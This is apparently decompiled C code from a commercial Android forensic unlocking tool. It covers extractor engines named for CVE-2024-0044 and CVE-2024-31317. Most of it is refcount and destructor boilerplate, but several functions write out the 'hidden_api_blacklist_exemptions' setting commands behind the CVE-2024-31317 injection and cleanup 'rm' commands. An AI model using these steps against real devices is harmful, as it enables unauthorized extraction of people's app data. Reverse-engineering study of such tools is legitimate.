/*
 * File: 15_live_device_agent_and_cve_extractor.c
 * Subsystem: Live Android On-Device Agent RPC (android_decrypt_main.so), CVE-2024-0044 / CVE-2024-31317 AppDataExtractor & REE Filesystem/Keystore Loaders
 * Original Units: AppDataExtractor.cpp, AndroidDeviceBinaryCommunication.cpp, AndroidDecryptRee.cpp (mount/dir/file readers & CKeystoreDirLoader/CKeystoreDbLoader)
 * VA Ranges: 0x1403bb400..0x1403c12d0, 0x14040e410..0x140413410, 0x140419f10..0x140436300
 * Module: F:\mobile_edit\android_unlocking (Complete End-to-End Android Unlocking Pipeline, Clean REA Edition)
 */

#include "../include/android_unlocking_structs.h"

/* [VA: 0x1403bb400 | MOBILeditForensic.exe.c:602397] */
undefined8 * FUN_1403bb400(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  param_1[1] = 0;
  param_1[2] = 0;
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  param_1[1] = *param_2;
  param_1[2] = param_2[1];
  plVar4 = (longlong *)param_2[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar5 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
    return param_1;
  }
  return param_1;
}


/* [VA: 0x1403bb4a0 | MOBILeditForensic.exe.c:602442] */
undefined8 * FUN_1403bb4a0(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  undefined8 local_18;
  undefined8 local_10;
  
  local_18 = *param_2;
  local_10 = param_2[1];
  param_2[1] = 0;
  *param_2 = 0;
  FUN_1403bb400(param_1,&local_18);
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_31317::vftable;
  QString::QString((QString *)(param_1 + 3));
  *(undefined4 *)(param_1 + 4) = 0;
  plVar4 = (longlong *)param_2[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return param_1;
}


/* [VA: 0x1403bb540 | MOBILeditForensic.exe.c:602485] */
undefined8 *
FUN_1403bb540(undefined8 *param_1,undefined8 *param_2,longlong *param_3,QString *param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  undefined8 *puVar4;
  longlong *plVar5;
  longlong lVar6;
  undefined8 uVar7;
  
  *param_1 = 0;
  param_1[1] = 0;
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  *param_1 = *param_2;
  param_1[1] = param_2[1];
  param_1[9] = 0;
  puVar4 = (undefined8 *)param_3[7];
  if (puVar4 != (undefined8 *)0x0) {
    uVar7 = (**(code **)*puVar4)(puVar4,param_1 + 2,param_3,param_4,param_1 + 2);
    param_1[9] = uVar7;
  }
  QString::QString((QString *)(param_1 + 10),param_4);
  param_1[0xb] = 0;
  plVar5 = (longlong *)param_2[1];
  if (plVar5 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar5 + 1;
    lVar6 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar6 == 1) {
      (**(code **)*plVar5)(plVar5);
      LOCK();
      piVar1 = (int *)((longlong)plVar5 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar5 + 8))(plVar5);
      }
    }
  }
  plVar5 = (longlong *)param_3[7];
  if (plVar5 != (longlong *)0x0) {
    (**(code **)(*plVar5 + 0x20))(plVar5,plVar5 != param_3);
    param_3[7] = 0;
  }
  return param_1;
}


/* [VA: 0x1403bb640 | MOBILeditForensic.exe.c:602544] */
void FUN_1403bb640(longlong param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  plVar4 = *(longlong **)(param_1 + 8);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403bb6a0 | MOBILeditForensic.exe.c:602577] */
void FUN_1403bb6a0(undefined8 *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  void *pvVar4;
  undefined8 *puVar5;
  longlong *plVar6;
  longlong lVar7;
  
  pvVar4 = (void *)*param_1;
  if (pvVar4 != (void *)0x0) {
    if (pvVar4 != (void *)0x0) {
      puVar5 = *(undefined8 **)((longlong)pvVar4 + 0x58);
      if (puVar5 != (undefined8 *)0x0) {
        (**(code **)*puVar5)(puVar5,1);
      }
      QString::~QString((QString *)((longlong)pvVar4 + 0x50));
      plVar6 = *(longlong **)((longlong)pvVar4 + 0x48);
      if (plVar6 != (longlong *)0x0) {
        (**(code **)(*plVar6 + 0x20))(plVar6,plVar6 != (longlong *)((longlong)pvVar4 + 0x10));
        *(undefined8 *)((longlong)pvVar4 + 0x48) = 0;
      }
      plVar6 = *(longlong **)((longlong)pvVar4 + 8);
      if (plVar6 != (longlong *)0x0) {
        LOCK();
        plVar1 = plVar6 + 1;
        lVar7 = *plVar1;
        *(int *)plVar1 = (int)*plVar1 + -1;
        UNLOCK();
        if ((int)lVar7 == 1) {
          (**(code **)*plVar6)(plVar6);
          LOCK();
          piVar2 = (int *)((longlong)plVar6 + 0xc);
          iVar3 = *piVar2;
          *piVar2 = *piVar2 + -1;
          UNLOCK();
          if (iVar3 == 1) {
            (**(code **)(*plVar6 + 8))(plVar6);
          }
        }
      }
      thunk_FUN_140e3676c(pvVar4);
    }
    return;
  }
  return;
}


/* [VA: 0x1403bb6b0 | MOBILeditForensic.exe.c:602629] */
void FUN_1403bb6b0(undefined8 *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403bb710 | MOBILeditForensic.exe.c:602663] */
void FUN_1403bb710(undefined8 *param_1)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  undefined8 *puVar6;
  QTypedArrayData<> *local_res8;
  undefined8 local_18;
  longlong *local_10;
  
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_0044::vftable;
  lVar5 = FUN_140399190((longlong *)param_1[1]);
  local_res8 = QString::fromAscii_helper("com.compelson.downgradetest",0x1b);
  puVar6 = FUN_140bba4b0(lVar5,&local_18,0x16,(QString *)&local_res8);
  FUN_1401191c0((longlong *)*puVar6);
  if (local_10 != (longlong *)0x0) {
    LOCK();
    plVar4 = local_10 + 1;
    lVar5 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_10)(local_10);
      LOCK();
      piVar1 = (int *)((longlong)local_10 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_10 + 8))(local_10);
      }
    }
  }
  QByteArray::~QByteArray((QByteArray *)(param_1 + 3));
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar5 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403bb800 | MOBILeditForensic.exe.c:602725] */
void FUN_1403bb800(longlong *param_1)

{
  QChar *pQVar1;
  longlong *plVar2;
  int *piVar3;
  int iVar4;
  longlong *plVar5;
  QChar *pQVar6;
  bool bVar7;
  longlong lVar8;
  undefined8 *puVar9;
  undefined2 *puVar10;
  QString *pQVar11;
  QTypedArrayData<> *local_res10;
  QTypedArrayData<> *local_res18;
  QTypedArrayData<> *local_res20;
  longlong local_b8;
  QChar *pQStack_b0;
  QTypedArrayData<> *local_a8;
  undefined1 *local_a0;
  QChar *pQStack_98;
  undefined1 *local_90;
  undefined8 local_88;
  QTypedArrayData<> *local_80;
  QString local_78 [8];
  undefined1 local_70 [8];
  longlong local_68;
  QChar *pQStack_60;
  undefined1 local_58 [8];
  undefined1 *local_50;
  QChar *pQStack_48;
  undefined1 local_40 [8];
  undefined1 *local_38;
  QChar *pQStack_30;
  
  local_res10 = (QTypedArrayData<> *)((ulonglong)local_res10 & 0xffffffff00000000);
  *param_1 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_31317::vftable;
  local_a8 = QString::fromAscii_helper("rm %1/%2;rm %1/%3",0x11);
  iVar4 = *(int *)(local_a8 + 4);
  pQStack_b0 = QString::data((QString *)&local_a8);
  local_b8 = (longlong)iVar4;
  local_res20 = QString::fromAscii_helper("unlockingStatus",0xf);
  iVar4 = *(int *)(local_res20 + 4);
  pQStack_98 = QString::data((QString *)&local_res20);
  local_40[0] = 2;
  local_a0 = (undefined1 *)(longlong)iVar4;
  local_38 = (undefined1 *)(longlong)iVar4;
  pQStack_30 = pQStack_98;
  local_res18 = QString::fromAscii_helper("unlockingData",0xd);
  iVar4 = *(int *)(local_res18 + 4);
  pQStack_98 = QString::data((QString *)&local_res18);
  local_58[0] = 2;
  local_a0 = (undefined1 *)(longlong)iVar4;
  local_50 = (undefined1 *)(longlong)iVar4;
  pQStack_48 = pQStack_98;
  local_res10 = QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
  iVar4 = *(int *)(local_res10 + 4);
  pQStack_60 = QString::data((QString *)&local_res10);
  local_70[0] = 2;
  local_a0 = local_70;
  pQStack_98 = (QChar *)local_58;
  local_90 = local_40;
  local_88 = 0;
  local_68 = (longlong)iVar4;
  QtPrivate::argToQString(local_78,&local_b8,3,&local_a0);
  QString::~QString((QString *)&local_res10);
  QString::~QString((QString *)&local_res18);
  QString::~QString((QString *)&local_res20);
  local_80 = QString::fromAscii_helper("com.compelson.mefconnector",0x1a);
  FUN_1403c07a0(param_1,(QString *)&local_80,local_78);
  QString::~QString((QString *)&local_80);
  QString::~QString(local_78);
  QString::~QString((QString *)&local_a8);
  local_res18 = QString::fromAscii_helper("null",4);
  local_res10 = (QTypedArrayData<> *)CONCAT44(local_res10._4_4_,0xf);
  bVar7 = QString::startsWith((QString *)(param_1 + 3),(QString *)&local_res18,1);
  if ((bVar7) || (*(int *)(param_1[3] + 4) == 0)) {
    bVar7 = true;
  }
  else {
    bVar7 = false;
  }
  QString::~QString((QString *)&local_res18);
  lVar8 = FUN_140399190((longlong *)param_1[1]);
  if (bVar7) {
    local_res10 = QString::fromAscii_helper
                            ("settings delete global hidden_api_blacklist_exemptions",0x36);
    puVar9 = FUN_140bba4b0(lVar8,&local_b8,0x22,(QString *)&local_res10);
    (**(code **)(*(longlong *)*puVar9 + 0xa8))();
    pQVar6 = pQStack_b0;
    if (pQStack_b0 != (QChar *)0x0) {
      LOCK();
      pQVar1 = pQStack_b0 + 8;
      iVar4 = *(int *)pQVar1;
      *(int *)pQVar1 = *(int *)pQVar1 + -1;
      UNLOCK();
      if (iVar4 == 1) {
        (*(code *)**(undefined8 **)pQStack_b0)(pQStack_b0);
        LOCK();
        pQVar1 = pQVar6 + 0xc;
        iVar4 = *(int *)pQVar1;
        *(int *)pQVar1 = *(int *)pQVar1 + -1;
        UNLOCK();
        if (iVar4 == 1) {
          (**(code **)(*(longlong *)pQVar6 + 8))(pQVar6);
        }
      }
    }
  }
  else {
    local_res18 = QString::fromAscii_helper
                            ("settings put global hidden_api_blacklist_exemptions \"%1\"",0x38);
    puVar10 = (undefined2 *)QChar::QChar((QChar *)&local_res10,0x20);
    pQVar11 = (QString *)QString::arg((QString *)&local_res18,&local_res20,param_1 + 3,0,*puVar10);
    puVar9 = FUN_140bba4b0(lVar8,&local_b8,0x22,pQVar11);
    (**(code **)(*(longlong *)*puVar9 + 0xa8))();
    pQVar6 = pQStack_b0;
    if (pQStack_b0 != (QChar *)0x0) {
      LOCK();
      pQVar1 = pQStack_b0 + 8;
      iVar4 = *(int *)pQVar1;
      *(int *)pQVar1 = *(int *)pQVar1 + -1;
      UNLOCK();
      if (iVar4 == 1) {
        (*(code *)**(undefined8 **)pQStack_b0)(pQStack_b0);
        LOCK();
        pQVar1 = pQVar6 + 0xc;
        iVar4 = *(int *)pQVar1;
        *(int *)pQVar1 = *(int *)pQVar1 + -1;
        UNLOCK();
        if (iVar4 == 1) {
          (**(code **)(*(longlong *)pQVar6 + 8))(pQVar6);
        }
      }
    }
    QString::~QString((QString *)&local_res18);
  }
  QString::clear((QString *)(param_1 + 3));
  QString::~QString((QString *)(param_1 + 3));
  *param_1 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  plVar5 = (longlong *)param_1[2];
  if (plVar5 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar5 + 1;
    lVar8 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar8 == 1) {
      (**(code **)*plVar5)(plVar5);
      LOCK();
      piVar3 = (int *)((longlong)plVar5 + 0xc);
      iVar4 = *piVar3;
      *piVar3 = *piVar3 + -1;
      UNLOCK();
      if (iVar4 == 1) {
        (**(code **)(*plVar5 + 8))(plVar5);
      }
    }
  }
  return;
}


/* [VA: 0x1403bbc30 | MOBILeditForensic.exe.c:602890] */
void FUN_1403bbc30(undefined8 *param_1)

{
  void *pvVar1;
  void *pvVar2;
  
  if (0xf < (ulonglong)param_1[0xb]) {
    pvVar1 = (void *)param_1[8];
    pvVar2 = pvVar1;
    if ((0xfff < param_1[0xb] + 1) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_1[10] = 0;
  param_1[0xb] = 0xf;
  *(undefined1 *)(param_1 + 8) = 0;
  FUN_140340fa0(param_1);
  return;
}


/* [VA: 0x1403bbca0 | MOBILeditForensic.exe.c:602916] */
void FUN_1403bbca0(undefined8 param_1,void *param_2)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  undefined8 *puVar4;
  longlong *plVar5;
  longlong lVar6;
  
  if (param_2 != (void *)0x0) {
    puVar4 = *(undefined8 **)((longlong)param_2 + 0x58);
    if (puVar4 != (undefined8 *)0x0) {
      (**(code **)*puVar4)(puVar4,1);
    }
    QString::~QString((QString *)((longlong)param_2 + 0x50));
    plVar5 = *(longlong **)((longlong)param_2 + 0x48);
    if (plVar5 != (longlong *)0x0) {
      (**(code **)(*plVar5 + 0x20))(plVar5,plVar5 != (longlong *)((longlong)param_2 + 0x10));
      *(undefined8 *)((longlong)param_2 + 0x48) = 0;
    }
    plVar5 = *(longlong **)((longlong)param_2 + 8);
    if (plVar5 != (longlong *)0x0) {
      LOCK();
      plVar1 = plVar5 + 1;
      lVar6 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if ((int)lVar6 == 1) {
        (**(code **)*plVar5)(plVar5);
        LOCK();
        piVar2 = (int *)((longlong)plVar5 + 0xc);
        iVar3 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*plVar5 + 8))(plVar5);
        }
      }
    }
    thunk_FUN_140e3676c(param_2);
  }
  return;
}


/* [VA: 0x1403bbd50 | MOBILeditForensic.exe.c:602963] */
undefined8 * FUN_1403bbd50(undefined8 *param_1,ulonglong param_2)

{
  *param_1 = std::_Ref_count_obj2<>::vftable;
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbd80 | MOBILeditForensic.exe.c:602975] */
undefined8 * FUN_1403bbd80(undefined8 *param_1,ulonglong param_2)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbe10 | MOBILeditForensic.exe.c:603012] */
undefined8 * FUN_1403bbe10(undefined8 *param_1,uint param_2)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  undefined8 *puVar6;
  QTypedArrayData<> *local_res8;
  undefined8 local_18;
  longlong *local_10;
  
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_0044::vftable;
  lVar5 = FUN_140399190((longlong *)param_1[1]);
  local_res8 = QString::fromAscii_helper("com.compelson.downgradetest",0x1b);
  puVar6 = FUN_140bba4b0(lVar5,&local_18,0x16,(QString *)&local_res8);
  FUN_1401191c0((longlong *)*puVar6);
  if (local_10 != (longlong *)0x0) {
    LOCK();
    plVar4 = local_10 + 1;
    lVar5 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_10)(local_10);
      LOCK();
      piVar1 = (int *)((longlong)local_10 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_10 + 8))(local_10);
      }
    }
  }
  QByteArray::~QByteArray((QByteArray *)(param_1 + 3));
  *param_1 = qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar5 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbf20 | MOBILeditForensic.exe.c:603077] */
longlong * FUN_1403bbf20(longlong *param_1,uint param_2)

{
  FUN_1403bb800(param_1);
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbf60 | MOBILeditForensic.exe.c:603089] */
longlong * FUN_1403bbf60(longlong *param_1,uint param_2)

{
  FUN_1403bb800(param_1);
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbfa0 | MOBILeditForensic.exe.c:603101] */
undefined8 * FUN_1403bbfa0(undefined8 *param_1,uint param_2)

{
  FUN_1403bbc30(param_1);
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403bbfe0 | MOBILeditForensic.exe.c:603113] */
undefined8 *
FUN_1403bbfe0(longlong param_1,undefined8 *param_2,undefined8 param_3,undefined8 *param_4)

{
  undefined8 *puVar1;
  QByteArray *this;
  char *pcVar2;
  undefined8 *local_res10 [2];
  undefined8 *local_res20;
  
  if (param_4 != (undefined8 *)0x0) {
    *param_4 = *(undefined8 *)(param_1 + 0x50);
  }
  local_res10[0] = param_2;
  puVar1 = (undefined8 *)FUN_140e361a4(0x20);
  if (puVar1 == (undefined8 *)0x0) {
    puVar1 = (undefined8 *)0x0;
  }
  else {
    pcVar2 = (char *)(param_1 + 0x40);
    if (0xf < *(ulonglong *)(param_1 + 0x58)) {
      pcVar2 = *(char **)pcVar2;
    }
    local_res20 = puVar1;
    this = (QByteArray *)
           QByteArray::QByteArray((QByteArray *)local_res10,pcVar2,*(int *)(param_1 + 0x50));
    FUN_140301410(puVar1);
    *puVar1 = qdrvman::CByteArrayInputStream::vftable;
    QByteArray::QByteArray((QByteArray *)(puVar1 + 2),this);
    puVar1[3] = 0;
    QByteArray::~QByteArray(this);
  }
  *param_2 = puVar1;
  if (puVar1 != (undefined8 *)0x0) {
    LOCK();
    *(int *)(puVar1 + 1) = *(int *)(puVar1 + 1) + 1;
    UNLOCK();
  }
  return param_2;
}


/* [VA: 0x1403bc090 | MOBILeditForensic.exe.c:603156] */
undefined8 * FUN_1403bc090(longlong param_1,undefined8 *param_2)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  puVar2 = (undefined8 *)FUN_140e361a4(0x20);
  if (puVar2 == (undefined8 *)0x0) {
    puVar2 = (undefined8 *)0x0;
  }
  else {
    uVar1 = *(undefined8 *)(param_1 + 0x60);
    FUN_140301020(puVar2);
    *puVar2 = COutputStreamForwarder::vftable;
    puVar2[3] = uVar1;
  }
  *param_2 = puVar2;
  if (puVar2 != (undefined8 *)0x0) {
    LOCK();
    *(int *)(puVar2 + 1) = *(int *)(puVar2 + 1) + 1;
    UNLOCK();
  }
  return param_2;
}


/* [VA: 0x1403bc100 | MOBILeditForensic.exe.c:603183] */
undefined8 FUN_1403bc100(void)

{
  return 1;
}


/* [VA: 0x1403bc110 | MOBILeditForensic.exe.c:603191] */
void FUN_1403bc110(longlong *param_1)

{
  if (param_1 != (longlong *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403bc11d. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)(*param_1 + 0x10))(param_1,1);
    return;
  }
  return;
}


/* [VA: 0x1403bc130 | MOBILeditForensic.exe.c:603205] */
void FUN_1403bc130(longlong param_1)

{
  longlong *plVar1;
  int iVar2;
  int *piVar3;
  longlong *plVar4;
  longlong lVar5;
  
  piVar3 = *(int **)(param_1 + 0x38);
  if (*piVar3 == 0) {
LAB_1403bc15b:
    FUN_1403bc690(*(QMapDataBase **)(param_1 + 0x38));
  }
  else if (*piVar3 != -1) {
    LOCK();
    iVar2 = *piVar3;
    *piVar3 = *piVar3 + -1;
    UNLOCK();
    if (iVar2 == 1) goto LAB_1403bc15b;
  }
  piVar3 = *(int **)(param_1 + 0x30);
  if (*piVar3 != 0) {
    if (*piVar3 == -1) goto LAB_1403bc189;
    LOCK();
    iVar2 = *piVar3;
    *piVar3 = *piVar3 + -1;
    UNLOCK();
    if (iVar2 != 1) goto LAB_1403bc189;
  }
  FUN_1403bc700(*(QMapDataBase **)(param_1 + 0x30));
LAB_1403bc189:
  plVar4 = *(longlong **)(param_1 + 0x18);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar3 = (int *)((longlong)plVar4 + 0xc);
      iVar2 = *piVar3;
      *piVar3 = *piVar3 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403bc1d0 | MOBILeditForensic.exe.c:603261] */
void FUN_1403bc1d0(void)

{
  return;
}


/* [VA: 0x1403bc1e0 | MOBILeditForensic.exe.c:603269] */
void FUN_1403bc1e0(longlong param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  bool bVar4;
  longlong *plVar5;
  bool bVar6;
  longlong lVar7;
  undefined8 *puVar8;
  QMessageLogger *this;
  QDebug *this_00;
  int iVar9;
  QTypedArrayData<> *local_res18;
  longlong local_res20;
  QByteArray local_a8 [8];
  QTypedArrayData<> *local_a0;
  undefined **local_98 [3];
  QByteArray local_80 [8];
  QDebug local_78 [8];
  undefined8 local_70;
  longlong *local_68;
  undefined8 local_60;
  longlong *local_58;
  QMessageLogger local_50 [40];
  
  bVar4 = false;
  iVar9 = 0;
  do {
    FUN_140301020(local_98);
    local_98[0] = qdrvman::CByteArrayOutputStream::vftable;
    QByteArray::QByteArray(local_80);
    lVar7 = FUN_140399190(*(longlong **)(param_1 + 8));
    local_res18 = QString::fromAscii_helper
                            ("settings get global hidden_api_blacklist_exemptions",0x33);
    puVar8 = FUN_140bba5a0(lVar7,&local_70,0x22,(QString *)&local_res18,local_98);
    FUN_1401191c0((longlong *)*puVar8);
    plVar5 = local_68;
    if (local_68 != (longlong *)0x0) {
      LOCK();
      plVar1 = local_68 + 1;
      lVar7 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if ((int)lVar7 == 1) {
        (**(code **)*local_68)(local_68);
        LOCK();
        piVar2 = (int *)((longlong)plVar5 + 0xc);
        iVar3 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*plVar5 + 8))(plVar5);
        }
      }
    }
    QByteArray::QByteArray(local_a8,local_80);
    bVar6 = QByteArray::startsWith(local_a8,"null");
    if (bVar6) {
LAB_1403bc2f4:
      bVar6 = true;
    }
    else {
      QByteArray::QByteArray((QByteArray *)&local_res20,local_80);
      bVar4 = true;
      if (*(int *)(local_res20 + 4) == 0) goto LAB_1403bc2f4;
      bVar6 = false;
    }
    if (bVar4) {
      bVar4 = false;
      QByteArray::~QByteArray((QByteArray *)&local_res20);
    }
    QByteArray::~QByteArray(local_a8);
    if (bVar6) {
      QByteArray::~QByteArray(local_80);
      FUN_140301040(local_98);
      return;
    }
    this = (QMessageLogger *)QMessageLogger::QMessageLogger(local_50,(char *)0x0,0,(char *)0x0);
    this_00 = (QDebug *)QMessageLogger::debug(this);
    QDebug::operator<<(this_00,"hidden_api_blacklist_exemptions not cleared before reboot");
    QDebug::~QDebug(local_78);
    lVar7 = FUN_140399190(*(longlong **)(param_1 + 8));
    local_a0 = QString::fromAscii_helper
                         ("settings delete global hidden_api_blacklist_exemptions",0x36);
    puVar8 = FUN_140bba4b0(lVar7,&local_60,0x22,(QString *)&local_a0);
    FUN_1401191c0((longlong *)*puVar8);
    plVar5 = local_58;
    if (local_58 != (longlong *)0x0) {
      LOCK();
      plVar1 = local_58 + 1;
      lVar7 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if ((int)lVar7 == 1) {
        (**(code **)*local_58)(local_58);
        LOCK();
        piVar2 = (int *)((longlong)plVar5 + 0xc);
        iVar3 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*plVar5 + 8))(plVar5);
        }
      }
    }
    QByteArray::~QByteArray(local_80);
    FUN_140301040(local_98);
    iVar9 = iVar9 + 1;
    if (4 < iVar9) {
      return;
    }
  } while( true );
}


/* [VA: 0x1403bc430 | MOBILeditForensic.exe.c:603387] */
QMapNodeBase * FUN_1403bc430(Color *param_1,QMapDataBase *param_2)

{
  QMapNodeBase *this;
  QMapNodeBase *pQVar1;
  
